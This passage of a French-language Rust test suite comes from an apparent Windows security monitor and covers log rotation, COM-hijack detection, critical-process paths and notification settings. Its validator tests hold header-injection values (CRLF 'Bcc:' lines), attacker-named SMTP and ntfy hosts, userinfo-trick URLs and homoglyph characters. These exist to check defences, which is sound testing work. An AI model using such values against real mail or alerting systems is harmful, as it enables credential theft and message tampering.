    // Sept rotations : générations 1 à 5 gardées, la plus récente en 1 ; rien au-delà de 5
    for (g, n) in (1..=5).zip((3..=7).rev()) {
        let contenu = std::fs::read_to_string(d.join(format!("journal.{g}.txt"))).unwrap();
        assert!(contenu.contains(&format!("premier {n}")), "journal.{g}.txt : {contenu}");
    }
    assert!(!d.join("journal.6.txt").exists());
    // Contenu sans heure lisible (ou vide, non UTF-8) : rotation quand même, intervalle « inconnu », jamais de panique
    std::fs::write(&journal, [0xFFu8, 0xFE, b'x']).unwrap();
    assert!(tourner_journal(&d).expect("rotation").contains("inconnu"));
    assert!(tourner_journal(&d).is_none(), "pas de journal : rien à tourner");
    let _ = std::fs::remove_dir_all(&d);
}

/// Ouvre `f` en lecture avec ce partage seulement (1 lecture, 2 écriture, 4 suppression), comme un compte lecteur
fn tenir(f: &std::path::Path, partage: u32) -> std::fs::File {
    use std::os::windows::fs::OpenOptionsExt;
    std::fs::OpenOptions::new().read(true).share_mode(partage).open(f).unwrap()
}

/// Audit du 2026-11-29, D-7 : journal.txt tenu ouvert sans partage de suppression ; la rotation refusée ne touche à aucune
/// génération (le décalage était fait avant le renommage : quatre générations sur cinq détruites en quelques lignes)
#[test]
fn journal_rotation_refusee_garde_les_generations() {
    use crate::commun::tourner_journal;
    let d = dossier_test("journal-tenu");
    let journal = d.join("journal.txt");
    let lire = |n: usize| std::fs::read_to_string(d.join(format!("journal.{n}.txt"))).unwrap_or_default();
    std::fs::write(&journal, "courant").unwrap();
    for g in 1..=5 {
        std::fs::write(d.join(format!("journal.{g}.txt")), format!("generation {g}")).unwrap();
    }
    let verrou = tenir(&journal, 0x3);
    assert!(std::fs::rename(&journal, d.join("essai.txt")).is_err(), "témoin : le renommage est refusé tant que le fichier est tenu");
    for n in 1..=6 {
        assert!(tourner_journal(&d).is_none(), "appel {n}");
        for g in 1..=5 {
            assert_eq!(lire(g), format!("generation {g}"), "appel {n}");
        }
    }
    assert_eq!(std::fs::read_to_string(&journal).unwrap(), "courant");
    // Témoin : relâché, la rotation se fait, la plus ancienne seule est remplacée
    drop(verrou);
    assert!(tourner_journal(&d).is_some());
    assert_eq!((lire(1), lire(2), lire(5)), ("courant".into(), "generation 1".into(), "generation 4".into()));
    let _ = std::fs::remove_dir_all(&d);
}

/// D-7, même défaut par une autre génération tenue (chacune à son tour) : seule la plus ancienne est remplacée, même si la
/// rotation est rappelée plusieurs fois ; le journal courant attend (journal.0.txt) et la rotation se termine une fois le
/// fichier relâché
#[test]
fn journal_rotation_generation_tenue() {
    use crate::commun::tourner_journal;
    for tenue in 1..=5 {
        let d = dossier_test(&format!("journal-generation-tenue-{tenue}"));
        let journal = d.join("journal.txt");
        let lire = |n: usize| std::fs::read_to_string(d.join(format!("journal.{n}.txt"))).unwrap_or_default();
        std::fs::write(&journal, "nouveau 1").unwrap();
        for g in 1..=5 {
            std::fs::write(d.join(format!("journal.{g}.txt")), format!("generation {g}")).unwrap();
        }
        let verrou = tenir(&d.join(format!("journal.{tenue}.txt")), 0x3);
        for n in 2..=6 {
            assert!(tourner_journal(&d).is_none(), "journal.{tenue} tenu, appel {n}");
            let gardees: Vec<String> = (0..=5).map(lire).collect();
            for g in 1..=4 {
                assert!(gardees.contains(&format!("generation {g}")), "journal.{tenue} tenu, appel {n} : generation {g} perdue, {gardees:?}");
            }
            if !journal.exists() {
                std::fs::write(&journal, format!("nouveau {n}")).unwrap();
            }
        }
        drop(verrou);
        assert!(tourner_journal(&d).is_some(), "journal.{tenue} relâché : rotation en attente terminée");
        let apres: Vec<String> = (1..=5).map(lire).collect();
        assert_eq!(apres, ["nouveau 1", "generation 1", "generation 2", "generation 3", "generation 4"], "journal.{tenue}");
        assert_eq!(std::fs::read_to_string(&journal).unwrap(), "nouveau 2", "rien de perdu dans le journal courant");
        assert!(tourner_journal(&d).is_some());
        assert_eq!((lire(1), lire(2)), ("nouveau 2".into(), "nouveau 1".into()));
        assert!(!d.join("journal.0.txt").exists(), "plus rien en attente");
        let _ = std::fs::remove_dir_all(&d);
    }
}

/// D-7 : rotation refusée, journal.txt ne dépasse pas son plafond ; la ligne est rendue en échec (donc dite ailleurs), et
/// l'écriture reprend, avec la ligne de rattrapage et celle de la rotation, quand le fichier est relâché
#[test]
fn journal_plafond_quand_la_rotation_echoue() {
    use crate::commun::{ecrire_ligne, EtatJournal, PLAFOND_JOURNAL, TAILLE_JOURNAL};
    let d = dossier_test("journal-plafond");
    let journal = d.join("journal.txt");
    let taille = || std::fs::metadata(&journal).unwrap().len();
    let f = std::fs::File::create(&journal).unwrap();
    f.set_len(TAILLE_JOURNAL + 1).unwrap();
    let verrou = tenir(&journal, 0x3);
    let mut etat = EtatJournal::default();
    // Témoin : sous le plafond, rotation refusée, la ligne est écrite
    assert!(ecrire_ligne(&d, "sous le plafond", &mut etat).is_ok());
    assert!(taille() > TAILLE_JOURNAL + 1 && etat.non_ecrites == 0);
    f.set_len(PLAFOND_JOURNAL).unwrap();
    assert!(ecrire_ligne(&d, "au plafond", &mut etat).is_err(), "au plafond : pas écrite");
    assert_eq!((taille(), etat.non_ecrites), (PLAFOND_JOURNAL, 1));
    drop(verrou);
    drop(f);
    assert!(ecrire_ligne(&d, "apres le verrou", &mut etat).is_ok());
    let texte = std::fs::read_to_string(&journal).unwrap();
    assert!(texte.contains("journal : rotation") && texte.contains("1 ligne(s) non écrite(s)") && texte.contains("apres le verrou"), "{texte}");
    assert!(texte.len() < 2000 && etat.non_ecrites == 0 && etat.rotations.is_empty());
    let _ = std::fs::remove_dir_all(&d);
}

/// Audit de F2, F2-2 : génération 5 tenue, une rotation en attente et journal.txt au plafond ; relâchée, la ligne suivante est
/// écrite (la rotation en attente se termine, puis journal.txt tourne à son tour), avec les deux lignes de rotation
#[test]
fn journal_relache_au_plafond_ligne_suivante_ecrite() {
    use crate::commun::{ecrire_ligne, EtatJournal, PLAFOND_JOURNAL, TAILLE_JOURNAL};
    let d = dossier_test("journal-relache");
    let journal = d.join("journal.txt");
    let grossir = |n: u64| std::fs::OpenOptions::new().create(true).truncate(false).write(true).open(&journal).unwrap().set_len(n).unwrap();
    for g in 1..=5 {
        std::fs::write(d.join(format!("journal.{g}.txt")), format!("generation {g}")).unwrap();
    }
    grossir(TAILLE_JOURNAL + 1);
    let verrou = tenir(&d.join("journal.5.txt"), 0x3);
    let mut etat = EtatJournal::default();
    assert!(ecrire_ligne(&d, "en attente", &mut etat).is_ok());
    assert!(d.join("journal.0.txt").exists() && etat.rotations.is_empty(), "témoin : rotation en attente");
    grossir(PLAFOND_JOURNAL);
    assert!(ecrire_ligne(&d, "perdue", &mut etat).is_err(), "témoin : au plafond, pas écrite");
    drop(verrou);
    assert!(ecrire_ligne(&d, "ligne suivante", &mut etat).is_ok(), "relâchée : écrite");
    let texte = std::fs::read_to_string(&journal).unwrap();
    assert_eq!(texte.matches("journal : rotation").count(), 2, "{texte}");
    assert!(texte.contains("1 ligne(s) non écrite(s)") && texte.ends_with("  ligne suivante\r\n"), "{texte}");
    assert!(!d.join("journal.0.txt").exists() && etat.rotations.is_empty());
    assert_eq!(std::fs::metadata(d.join("journal.1.txt")).unwrap().len(), PLAFOND_JOURNAL);
    assert_eq!(std::fs::read_to_string(d.join("journal.5.txt")).unwrap(), "generation 3");
    let _ = std::fs::remove_dir_all(&d);
}

/// Audit de F2, F2-4 : violation de partage passagère (erreur 32 seule) essayée de nouveau, deux fois au plus ; un verrou qui
/// dure n'est attendu qu'à la première ligne perdue
#[test]
fn journal_violation_passagere_essayee() {
    use crate::commun::{ecrire_texte, ouvrir_avec_essais, EtatJournal};
    let pause = std::time::Duration::from_millis(1);
    let essayer = |echecs: u32, code: i32| {
        let mut appels = 0;
        let r = ouvrir_avec_essais(2, pause, || {
            appels += 1;
            if appels <= echecs { Err(std::io::Error::from_raw_os_error(code)) } else { Ok(()) }
        });
        (r.is_ok(), appels)
    };
    assert_eq!(essayer(0, 32), (true, 1));
    assert_eq!(essayer(1, 32), (true, 2));
    assert_eq!(essayer(2, 32), (true, 3));
    assert_eq!(essayer(9, 32), (false, 3), "borné");
    assert_eq!(essayer(1, 5), (false, 1), "accès refusé : pas d'essai");
    assert_eq!(essayer(1, 112), (false, 1), "disque plein : pas d'essai");
    let mut etat = EtatJournal::default();
    let mut appels = 0;
    for attendu in [3, 4, 5] {
        assert!(ecrire_texte("x", &mut etat, 0, || { appels += 1; Err::<Vec<u8>, _>(std::io::Error::from_raw_os_error(32)) }).is_err());
        assert_eq!(appels, attendu, "trois ouvertures pour la première ligne, une ensuite");
    }
    assert!(etat.non_ecrites == 3 && !etat.coupee, "rien d'ouvert, rien de coupé");
    // F2-12, verrou clignotant : l'écriture réussie garde l'heure des essais ; pas de nouvel essai avant une seconde
    // (instants posés par l'essai : il ne dépend pas de la vitesse de la machine)
    assert!(ecrire_texte("y", &mut etat, 0, || Ok(Vec::new())).is_ok());
    assert!(etat.non_ecrites == 0 && etat.dernier_essai.is_some(), "heure des essais gardée");
    let (maintenant, seconde) = (std::time::Instant::now(), std::time::Duration::from_secs(1));
    for (dernier, attendu) in [(Some(maintenant + 60 * seconde), 1), (maintenant.checked_sub(2 * seconde), 3), (None, 3)] {
        let mut etat = EtatJournal { dernier_essai: dernier, ..Default::default() };
        let mut appels = 0;
        assert!(ecrire_texte("z", &mut etat, 0, || { appels += 1; Err::<Vec<u8>, _>(std::io::Error::from_raw_os_error(32)) }).is_err());
        assert_eq!(appels, attendu, "{dernier:?}");
    }
}

/// Audit de F2, F2-5 : écriture coupée (disque plein) ; la ligne suivante commence sur sa propre ligne, sans ligne vide ensuite
#[test]
fn journal_ligne_coupee_puis_fin_de_ligne() {
    use crate::commun::{ecrire_texte, EtatJournal};
    let w = EcrivainEssai::default();
    let mut etat = EtatJournal::default();
    // Longueur lue avant l'appel (F2-11) : un emprunt gardé pendant l'écriture ferait paniquer l'écrivain d'essai
    let ecrire = |ligne: &str, etat: &mut EtatJournal| {
        let taille = w.recu.borrow().len() as u64;
        ecrire_texte(ligne, etat, taille, || Ok(w.clone()))
    };
    assert!(ecrire("avant", &mut etat).is_ok());
    w.panne.set(1);
    assert!(ecrire("coupee", &mut etat).is_err() && etat.coupee);
    w.panne.set(0);
    assert!(ecrire("apres", &mut etat).is_ok() && !etat.coupee);
    assert!(ecrire("ensuite", &mut etat).is_ok());
    let texte = String::from_utf8_lossy(&w.recu.borrow()).into_owned();
    let lignes: Vec<&str> = texte.lines().collect();
    assert_eq!(lignes.len(), 5, "{texte}");
    assert!(lignes[0].ends_with("  avant") && lignes[1].len() == 3, "{texte}");
    assert!(lignes[2].contains("1 ligne(s) non écrite(s)") && lignes[3].ends_with("  apres") && lignes[4].ends_with("  ensuite"), "{texte}");
}

/// Audit du 2026-11-29, D-22 : journal.txt tenu ouvert sans partage d'écriture ; chaque ligne non écrite est rendue en échec et
/// comptée, et le retour est dit dans le journal
#[test]
fn journal_lignes_non_ecrites_comptees() {
    use crate::commun::{ecrire_ligne, EtatJournal};
    let d = dossier_test("journal-muet");
    let journal = d.join("journal.txt");
    let mut etat = EtatJournal::default();
    // Témoin : sans verrou, la ligne est écrite et rien n'est compté
    assert!(ecrire_ligne(&d, "avant", &mut etat).is_ok());
    assert!(etat.non_ecrites == 0 && std::fs::read_to_string(&journal).unwrap().ends_with("  avant\r\n"));
    let verrou = tenir(&journal, 0x1);
    for n in 1..=2 {
        let r = ecrire_ligne(&d, "pendant", &mut etat);
        assert!(r.as_ref().is_err_and(|e| !e.is_empty()), "{r:?}");
        assert_eq!(etat.non_ecrites, n);
    }
    drop(verrou);
    assert!(ecrire_ligne(&d, "apres", &mut etat).is_ok());
    assert!(ecrire_ligne(&d, "ensuite", &mut etat).is_ok());
    let texte = std::fs::read_to_string(&journal).unwrap();
    let lignes: Vec<&str> = texte.lines().collect();
    assert_eq!(lignes.len(), 4, "{texte}");
    assert!(lignes[0].ends_with("  avant") && lignes[2].ends_with("  apres") && lignes[3].ends_with("  ensuite"), "{texte}");
    assert!(lignes[1].contains("2 ligne(s) non écrite(s)"), "{texte}");
    assert_eq!(etat.non_ecrites, 0);
    let _ = std::fs::remove_dir_all(&d);
}

/// D-22 : au journal Application (lisible par tout compte interactif), le compte cumulé et la raison seulement, jamais le
/// texte d'une ligne ; au plus un événement par minute
#[test]
fn journal_evenement_de_perte_sans_texte_et_limite() {
    use crate::commun::{evenement_de_perte, DELAI_EVENEMENT_PERTE};
    let (t0, s) = (std::time::Instant::now(), std::time::Duration::from_secs);
    assert_eq!(DELAI_EVENEMENT_PERTE, s(60));
    let mut dernier = None;
    let e = evenement_de_perte(&mut dernier, 1, "violation\r\nde partage", t0).expect("première perte : dite aussitôt");
    assert_eq!(e, "journal.txt : 1 ligne(s) non écrite(s) depuis le démarrage, dernière raison : violation  de partage");
    for n in 2..=60 {
        assert!(evenement_de_perte(&mut dernier, n, "x", t0 + s(n - 1)).is_none(), "{} s : moins d'une minute", n - 1);
    }
    let e = evenement_de_perte(&mut dernier, 61, "plafond", t0 + s(60)).expect("une minute après");
    assert!(e.contains("61 ligne(s)") && e.ends_with("plafond"), "compte cumulé : {e}");
    assert!(evenement_de_perte(&mut dernier, 62, "x", t0 + s(119)).is_none(), "la minute repart du dernier événement");
    assert!(evenement_de_perte(&mut dernier, 63, "x", t0).is_none(), "horloge en retard : pas d'événement, pas de panique");
    // Branchement : le seul événement qui porte le texte d'une ligne reste celui de la racine non vérifiée (C-1)
    let commun = include_str!("commun.rs").replace("\r\n", "\n");
    let i = commun.find("\npub fn journal(message: &str) {").unwrap();
    let corps = &commun[i..i + commun[i..].find("\n}\n").unwrap()];
    // Verrous relâchés avant l'écriture au journal Application (audit de F2, F2-3) : pris dans un bloc fermé avant elle, et
    // après la sortie de la racine non vérifiée
    let verrous = corps.find("\n    {\n").expect("bloc des verrous");
    let fin = verrous + corps[verrous..].find("\n    }\n").expect("fin du bloc");
    for v in ["ETAT.lock()", "DERNIER.lock()", "evenement = evenement_de_perte(&mut dernier, total, &raison, std::time::Instant::now());"] {
        assert!(corps.find(v).is_some_and(|p| verrous < p && p < fin), "{v} hors du bloc");
    }
    assert!(!corps[verrous..fin].contains("journal_evenements("), "écriture au journal Application sous verrou");
    assert!(corps[fin..].contains("if let Some(texte) = evenement {\n        crate::natif::journal_evenements(&texte, false);"));
    assert_eq!(corps.matches("journal_evenements(").count(), 2, "racine non vérifiée (C-1), perte");
    assert_eq!(corps.matches("&propre").count(), 2, "texte de la ligne : racine non vérifiée (C-1), journal.txt");
    assert!(!corps.contains("{propre}"));
}

/// D-22 : constat à la première ligne non écrite, puis à une hausse une fois par 24 h au plus ; le compteur va au fil « sante »
#[test]
fn sante_journal_du_service_incomplet() {
    let mut s = crate::sante::Sante::default();
    let t0 = 1_000_000;
    assert!(s.observer_journal(0, t0).is_none(), "rien de perdu : rien");
    let a = s.observer_journal(1, t0).expect("première ligne non écrite");
    assert_eq!(sante_regles(&[a.clone()]), [("SAN-013".to_string(), "Alerte".to_string(), "journal du service".to_string())]);
    assert!(a.raisons.contains("1 ligne(s)") && a.raisons.contains("texte est perdu") && !a.raisons.contains("Application"), "{}", a.raisons);
    assert!(s.observer_journal(9, t0 + 60).is_none(), "hausse : pas avant 24 h");
    assert!(s.observer_journal(9, t0 + 200_000).is_some(), "hausse après 24 h");
    assert!(s.observer_journal(9, t0 + 400_000).is_none(), "rien de nouveau");
    assert!(s.observer_siem(crate::siem::CompteursSiem { pertes: 1, ..Default::default() }, t0).is_some(), "compté à part du SIEM");
    assert!(include_str!("moniteur.rs").contains("constats.extend(sante.observer_journal(commun::lignes_non_ecrites(), t));"));
    let commun = include_str!("commun.rs").replace("\r\n", "\n");
    let i = commun.find("\npub fn journal(message: &str) {").unwrap();
    let corps = &commun[i..i + commun[i..].find("\n}\n").unwrap()];
    for piece in ["if let Err(raison) = ecrire_ligne(dossier(), &propre, &mut etat) {", "LIGNES_NON_ECRITES.fetch_add(1"] {
        assert!(corps.contains(piece), "{piece} absent de journal()");
    }
}

#[test]
fn chemins_des_pilotes() {
    let w = crate::natif::dossier_windows();
    assert_eq!(crate::hygiene::chemin_image(r"\SystemRoot\System32\drivers\x.sys").to_string_lossy().to_lowercase(), format!(r"{w}\System32\drivers\x.sys").to_lowercase());
    assert_eq!(crate::hygiene::chemin_image(r"\??\C:\Temp\y.sys").to_string_lossy(), r"C:\Temp\y.sys");
    assert_eq!(crate::hygiene::chemin_image(r"System32\drivers\z.sys").to_string_lossy().to_lowercase(), format!(r"{w}\System32\drivers\z.sys").to_lowercase());
}

#[test]
fn tache_com_cible_le_serveur_du_clsid() {
    // Tâche planifiée à gestionnaire COM (Wininet\CacheTask, présente sur tout Windows) : la cible est la DLL du
    // CLSID, pas le dossier System32\COM trouvé en cherchant « COM » (signataire vide, donc « NON SIGNÉ » à tort)
    let w = crate::natif::dossier_windows();
    let c = crate::persistance::cible("COM {0358B920-0AC7-461F-98F4-58E32CD89148}");
    assert_eq!(c.to_lowercase(), format!(r"{w}\system32\wininet.dll").to_lowercase());
    // CLSID inconnu : aucune cible (signataire « ? »), jamais un dossier
    assert_eq!(crate::persistance::cible("COM {00000000-0000-0000-0000-0000000000D4}"), "");
    // Un nom relatif ne se résout jamais en dossier (ici System32\COM)
    assert_ne!(crate::persistance::cible("COM").to_lowercase(), format!(r"{w}\system32\com").to_lowercase());
}

#[test]
fn tache_com_hors_windows_sans_serveur_signalee() {
    // Détournement COM : tâche hors \Microsoft\Windows\ dont le CLSID n'est pas enregistré pour la machine (HKCU,
    // non lu) ou dont le serveur manque. Ne doit jamais sortir sans remarque
    let tache = |nom: &str, cible: &str| crate::commun::EntreeDemarrage {
        categorie: "Tâche planifiée".into(), nom: nom.into(), commande: "COM {00000000-0000-0000-0000-0000000000D4}".into(),
        cible: cible.into(), signataire: "?".into(), ..Default::default()
    };
    let absent = format!(r"{}\d4t-absent-{}.dll", crate::natif::dossier_systeme(), std::process::id());
    for (nom, c) in [(r"\Mise a jour", ""), (r"\Microsoft\Office\Tache", ""), (r"\Mise a jour", absent.as_str())] {
        assert!(crate::persistance::evaluer(&tache(nom, c)).contains("serveur COM non enregistré"), "{nom} / {c}");
    }
    // Tâche livrée avec Windows au CLSID non enregistré : pas de bruit
    assert_eq!(crate::persistance::evaluer(&tache(r"\Microsoft\Windows\Wininet\X", "")), "");
    // ClassId sans accolades (accepté et gardé tel quel par Windows) : la remarque ne se contourne pas
    let mut sans = tache(r"\Mise a jour", "");
    sans.commande = "COM 00000000-0000-0000-0000-0000000000D4".into();
    assert!(crate::persistance::evaluer(&sans).contains("serveur COM non enregistré"));
    // et le relevé le ramène à la forme reconnue, résolue comme les autres
    let wininet = "0358B920-0AC7-461F-98F4-58E32CD89148";
    for id in [wininet.to_string(), format!("{{{wininet}}}"), format!("  {{{wininet}}} ")] {
        assert_eq!(crate::persistance::commande_com(&id), format!("COM {{{wininet}}}"), "{id}");
    }
    let w = crate::natif::dossier_windows();
    assert_eq!(crate::persistance::cible(&crate::persistance::commande_com(wininet)).to_lowercase(), format!(r"{w}\system32\wininet.dll").to_lowercase());
}

// ------------------------------------------------------------ décisions (un test par correctif des revues)

fn alerte(niveau: &str, destination: &str, raisons: &str, score: i32) -> crate::commun::Alerte {
    crate::commun::Alerte {
        niveau: niveau.into(), destination: destination.into(), raisons: raisons.into(), score,
        processus: "réseau local".into(), mitre: "T1557.003".into(), heure: "2026-10-22 10:00:00".into(), ..Default::default()
    }
}

/// Audit AUD5-01 : la protection des processus critiques se contentait du nom et d'un chemin qui COMMENÇAIT par le
/// dossier Windows : une copie de powershell.exe nommée explorer.exe dans C:\Windows\Tasks (où tout compte peut écrire)
/// échappait à la suspension d'un rançongiciel. Chemin exact maintenant.
#[test]
fn audit_processus_critiques_par_chemin_exact() {
    use crate::reponse::chemin_critique as critique;
    let w = r"C:\Windows";
    for c in [r"C:\Windows\System32\svchost.exe", r"C:\WINDOWS\system32\LSASS.EXE", r"C:\Windows\explorer.exe", r"C:\Windows\System32\csrss.exe"] {
        assert!(critique(c, w), "{c}");
    }
    for c in [r"C:\Windows\Tasks\explorer.exe", r"C:\Windows\Temp\svchost.exe", r"C:\Windows\System32\spool\drivers\color\svchost.exe",
              r"C:\WindowsX\explorer.exe", r"C:\Windows\System32\..\Tasks\svchost.exe", r"D:\Windows\explorer.exe", r"C:\Users\x\explorer.exe",
              r"C:\Windows\System32\notepad.exe", r"C:\Windows\SysWOW64\explorer.exe"] {
        assert!(!critique(c, w), "{c} : pas un processus critique");
    }
    assert!(critique(r"C:\Windows\explorer.exe", r"C:\Windows\"), "dossier Windows avec barre finale");
}

#[test]
fn b1_leurre_touche_par_rundll32_suspendu() {
    // rundll32 : binaire Windows, mais ni logiciel connu ni processus critique → suspendu
    assert!(crate::vol_donnees::suspendre_leurre(true, false, false));
    // processus critique (svchost partagé…) : jamais
    assert!(!crate::vol_donnees::suspendre_leurre(true, false, true));
    // sauvegarde connue et signée : jamais
    assert!(!crate::vol_donnees::suspendre_leurre(true, true, false));
    // réponse automatique désactivée : jamais
    assert!(!crate::vol_donnees::suspendre_leurre(false, false, false));
}

#[test]
fn b2_noms_des_leurres_dans_le_dossier_des_secrets() {
    assert!(crate::hygiene::FICHIER_NOMS.starts_with("secrets\\"));
    assert!(crate::hygiene::FICHIER_LEURRES.starts_with("secrets\\"));
}

#[test]
fn b3_vraie_alerte_visible_parmi_300_usurpations() {
    let mut lot: Vec<_> = (1..=300).map(|i| alerte("Critique", &format!("serveur DHCP 192.168.1.{i}"),
        "SERVEUR DHCP PIRATE probable", 12)).collect();
    let mut vraie = alerte("Critique", "passerelle 192.168.1.254", "USURPATION ARP probable", 12);
    vraie.mitre = "T1557.002".into();
    lot.insert(150, vraie);
    let t = crate::notifications::texte(&lot);
    assert!(t.contains("USURPATION ARP"), "l'alerte unique doit apparaître");
    assert!(t.contains("300 × serveur DHCP"), "les 300 usurpations doivent tenir sur une ligne : {t}");
    assert!(t.find("USURPATION ARP").unwrap() < t.find("300 ×").unwrap(), "l'alerte unique d'abord");
}

/// Audit AUD6-02 et AUD3-07 : un serveur SMTP changé sans nouveau mot de passe recevait l'ancien (le dialogue de
/// confirmation ne montrait pas le serveur) ; une fin de ligne dans l'expéditeur ou les destinataires ajoutait des
/// en-têtes au message
#[test]
fn audit_notifications_secret_jamais_envoye_a_un_autre_serveur() {
    use crate::commun::ConfigNotifications;
    use crate::notifications::{preparer, Secrets};
    let actuelle = ConfigNotifications { smtp_serveur: "smtp.exemple.test".into(), smtp_utilisateur: "alertes".into(), ..Default::default() };
    let actuels = Secrets { ntfy_url: "https://ntfy.exemple.test/a".into(), ..Default::default() };
    let essai = |nouvelle: &ConfigNotifications, s: Secrets| { let mut s = s; preparer(&actuelle, nouvelle, &actuels, &mut s).map(|_| s) };
    // Même serveur, même compte, sans nouveau mot de passe : l'ancien est gardé
    assert_eq!(essai(&actuelle, Secrets::default()).unwrap().smtp_mot_de_passe, "");
    // Serveur, port ou compte changé sans nouveau mot de passe : l'ancien est effacé
    for n in [
        ConfigNotifications { smtp_serveur: "smtp.attaquant.test".into(), ..actuelle.clone() },
        ConfigNotifications { smtp_port: 2525, ..actuelle.clone() },
        ConfigNotifications { smtp_utilisateur: "autre".into(), ..actuelle.clone() },
    ] {
        assert_eq!(essai(&n, Secrets::default()).unwrap().smtp_mot_de_passe, "-", "{}:{} {}", n.smtp_serveur, n.smtp_port, n.smtp_utilisateur);
    }
    // Sécurité SMTP changée (TLS vers « aucune ») sans nouveau mot de passe : effacé (il partirait en clair)
    assert_eq!(essai(&ConfigNotifications { smtp_securite: "aucune".into(), ..actuelle.clone() }, Secrets::default()).unwrap().smtp_mot_de_passe, "-");
    // Nouveau mot de passe fourni avec le nouveau serveur : gardé
    let n = ConfigNotifications { smtp_serveur: "smtp2.exemple.test".into(), ..actuelle.clone() };
    assert_eq!(essai(&n, Secrets { smtp_mot_de_passe: "nouveau".into(), ..Default::default() }).unwrap().smtp_mot_de_passe, "nouveau");
    // Adresse ntfy changée sans nouveau jeton : jeton effacé ; même adresse : gardé
    assert_eq!(essai(&actuelle, Secrets { ntfy_url: "https://ntfy.attaquant.test/b".into(), ..Default::default() }).unwrap().ntfy_jeton, "-");
    assert_eq!(essai(&actuelle, Secrets { ntfy_url: "https://ntfy.exemple.test/a".into(), ..Default::default() }).unwrap().ntfy_jeton, "");
    // Adresses ntfy et Teams : homoglyphes, espaces et caractères invisibles refusés ; adresse ordinaire acceptée
    for u in ["https://ntfy.\u{0455}h/sujet", "https://ntfy.sh/a b", "https://ntfy.sh/a\u{200B}", "https://ntfy.sh/a\r\nX: y"] {
        assert!(essai(&actuelle, Secrets { ntfy_url: u.into(), ..Default::default() }).is_err(), "{u:?}");
        assert!(essai(&actuelle, Secrets { teams_url: u.into(), ..Default::default() }).is_err(), "{u:?}");
    }
    assert!(essai(&actuelle, Secrets { ntfy_url: "https://ntfy.sh/mon-sujet".into(), ..Default::default() }).is_ok());
    // Forme de l'adresse : compte, barre oblique inverse, autre schéma refusés ; port accepté ; « - » efface
    for u in [r"https://ntfy.sh\@evil.test/sujet", "https://ntfy.sh@evil.test/sujet", "http://ntfy.sh/sujet", "https://:443/x", "https://ntfy.sh:44a/x", "ftp://x/y"] {
        assert!(essai(&actuelle, Secrets { ntfy_url: u.into(), ..Default::default() }).is_err(), "{u:?}");
        assert!(essai(&actuelle, Secrets { teams_url: u.into(), ..Default::default() }).is_err(), "{u:?}");
    }
    for u in ["https://ntfy.exemple.test:8443/a", "https://prod-01.westeurope.logic.azure.com/workflows/x?api-version=1", "-"] {
        assert!(essai(&actuelle, Secrets { teams_url: u.into(), ..Default::default() }).is_ok(), "{u:?}");
    }
    // Caractères de contrôle : refus (en-têtes ajoutés)
    for n in [
        ConfigNotifications { expediteur: "a@exemple.test\r\nBcc: x@attaquant.test".into(), ..actuelle.clone() },
        ConfigNotifications { destinataires: "b@exemple.test\nBcc: x@attaquant.test".into(), ..actuelle.clone() },
        ConfigNotifications { smtp_serveur: "smtp.exemple.test\0".into(), ..actuelle.clone() },
        ConfigNotifications { expediteur: "a@exemple.test\u{202E}tset.tnaquatta".into(), ..actuelle.clone() },
        ConfigNotifications { destinataires: "b@exemple\u{200B}.test".into(), ..actuelle.clone() },
    ] {
        assert!(essai(&n, Secrets::default()).is_err());
    }
}

/// Audit AUD3-06 : CEF n'échappait que les fins de ligne ; NUL, ESC et tabulations passaient vers le SIEM
#[test]
fn audit_cef_sans_caractere_de_controle() {
    let mut a = alerte("Alerte", "dest\u{1b}[31m\u{0}x", "raison\twith\u{7}bell", 5);
    a.processus = "p\u{0}r\u{1b}oc".into();
    let ligne = crate::export::cef(&a);
    assert!(!ligne.chars().any(char::is_control), "{ligne:?}");
}

#[test]
fn notifications_critiques_jamais_retenues() {
    let lot = vec![alerte("Critique", "a", "x", 10), alerte("Alerte", "b", "y", 5)];
    // plafond atteint : la critique part, l'autre est retenue
    let (envoi, retenues, compte) = crate::notifications::repartir(lot.clone(), 10, 10);
    assert_eq!((envoi.len(), retenues, compte), (1, 1, false));
    assert_eq!(envoi[0].niveau, "Critique");
    // sous le plafond : tout part et l'envoi compte
    let (envoi, retenues, compte) = crate::notifications::repartir(lot, 0, 10);
    assert_eq!((envoi.len(), retenues, compte), (2, 0, true));
}

#[test]
fn editeurs_compares_exactement() {
    use crate::vol_donnees::editeur_correspond;
    assert!(editeur_correspond("Brave Software, Inc.", &["Brave Software, Inc."]));
    assert!(editeur_correspond("BRAVE SOFTWARE INC", &["Brave Software, Inc."]), "casse et ponctuation ignorées");
    assert!(!editeur_correspond("Brave Heart SARL", &["Brave Software, Inc."]));
    assert!(!editeur_correspond("Box, Inc. Fake Ltd", &["Box, Inc."]));
    assert!(!editeur_correspond("", &["Google LLC"]));
}

#[test]
fn blocages_leves_a_expiration_ou_hors_liste() {
    use crate::commun::Blocage;
    let b = |cible: &str, raison: &str, expire: &str| Blocage { type_: "parefeu".into(), cible: cible.into(), raison: raison.into(), date: String::new(), expire: expire.into() };
    let l = vec![
        b("1.1.1.1", "blocage automatique : Spamhaus", "2026-10-29 10:00:00"),
        b("2.2.2.2", "blocage automatique : Spamhaus", "2026-10-21 10:00:00"),
        b("3.3.3.3", "blocage manuel", ""),
    ];
    let listee = |ip: &str| ip != "1.1.1.1";
    let r = crate::moniteur::blocages_a_lever(&l, "2026-10-22 10:00:00", true, listee);
    let cibles: Vec<&str> = r.iter().map(|x| x.1.as_str()).collect();
    assert_eq!(cibles, vec!["1.1.1.1", "2.2.2.2"], "hors liste et expiré levés, manuel conservé");
    // listes pas encore chargées : seule l'expiration compte (sinon tout serait débloqué au démarrage)
    let r = crate::moniteur::blocages_a_lever(&l, "2026-10-22 10:00:00", false, |_| false);
    assert_eq!(r.len(), 1);
}

#[test]
fn baseline_reglage_asr_partage_conserve() {
    use crate::baseline::{reglages_partages, REGLES};
    let asr: Vec<&crate::baseline::Regle> = REGLES.iter().filter(|r| r.id.starts_with("asr.")).collect();
    assert!(asr.len() >= 2);
    // on annule la première règle ASR : ExploitGuard_ASR_Rules doit rester, puisque la deuxième l'utilise
    let retires = vec![(r"SOFTWARE\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR".to_string(), "ExploitGuard_ASR_Rules".to_string())];
    let garder = reglages_partages(&retires, &asr[1..]);
    assert_eq!(garder.len(), 1);
    assert_eq!(garder[0].1, "ExploitGuard_ASR_Rules");
    // plus aucune règle ASR appliquée : rien à conserver
    assert!(reglages_partages(&retires, &[]).is_empty());
}

#[test]
fn baseline_b1_sauvegarde_en_echec_rien_n_est_modifie() {
    // Relecture de la baseline du 2026-11-20, B1 : la sauvegarde du retour arrière passe d'abord ; si elle échoue,
